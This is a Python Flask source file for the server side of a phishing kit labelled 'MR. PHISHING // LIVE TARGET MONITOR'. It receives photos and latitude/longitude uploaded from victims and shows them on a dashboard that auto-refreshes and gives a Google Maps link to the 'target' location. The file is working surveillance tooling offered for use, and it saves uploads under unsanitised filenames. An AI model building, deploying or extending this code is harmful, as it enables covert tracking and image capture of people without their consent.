from flask import Flask, request, jsonify, send_from_directory, render_template_string
import os

app = Flask(__name__)
UPLOAD_FOLDER = "uploads"
os.makedirs(UPLOAD_FOLDER, exist_ok=True)
latest_location = {"lat": None, "lng": None}

HTML_PANEL = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>MR. PHISHING // TARGET PANEL</title>
<style>
  body { background: #0a0a0c; color: #00ff66; font-family: monospace; margin: 0; padding: 20px; }
  h1 { border-bottom: 1px solid #00ff66; padding-bottom: 10px; font-size: 20px; letter-spacing: 2px; }
  .loc-box { background: #111518; border: 1px solid #00ff66; padding: 15px; margin-bottom: 20px; }
  .loc-box a { color: #ff3366; text-decoration: none; font-weight: bold; }
  .grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(220px, 1fr)); gap: 15px; }
  .card { background: #111518; border: 1px solid #223328; padding: 8px; }
  .card img { width: 100%; height: 240px; object-fit: cover; display: block; }
  .card span { display: block; font-size: 11px; color: #88aa99; margin-top: 6px; }
</style>
</head>
<body>
  <h1>[ MR. PHISHING // LIVE TARGET MONITOR ]</h1>
  <div class="loc-box" id="loc">TARGET LOCATION: WAITING FOR SIGNAL...</div>
  <div class="grid" id="photos"></div>

<script>
async function refreshData() {
  const res = await fetch('/api/data');
  const data = await res.json();
  const locDiv = document.getElementById('loc');
  if (data.location.lat) {
    const url = `https://maps.google.com/?q=${data.location.lat},${data.location.lng}`;
    locDiv.innerHTML = `TARGET LOCATION: ${data.location.lat}, ${data.location.lng} &nbsp;|&nbsp; <a href="${url}" target="_blank">[ OPEN IN GOOGLE MAPS ]</a>`;
  }
  const photosDiv = document.getElementById('photos');
  photosDiv.innerHTML = data.photos.map(p =>
    `<div class="card"><img src="/uploads/${p}"><span>${p}</span></div>`
  ).join('');
}
refreshData();
setInterval(refreshData, 3000);
</script>
</body>
</html>
"""

@app.route("/")
def index():
    return render_template_string(HTML_PANEL)

@app.route("/upload", methods=["POST"])
def upload_file():
    for key in request.files:
        f = request.files[key]
        f.save(os.path.join(UPLOAD_FOLDER, f.filename))
    return "OK", 200

@app.route("/upload/location", methods=["POST"])
def upload_location():
    latest_location["lat"] = request.form.get("lat")
    latest_location["lng"] = request.form.get("lng")
    return "OK", 200

@app.route("/api/data")
def api_data():
    files = [f for f in os.listdir(UPLOAD_FOLDER) if f.endswith(".jpg")]
    files.sort(reverse=True)
    return jsonify({"location": latest_location, "photos": files})

@app.route("/uploads/<filename>")
def get_image(filename):
    return send_from_directory(UPLOAD_FOLDER, filename)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
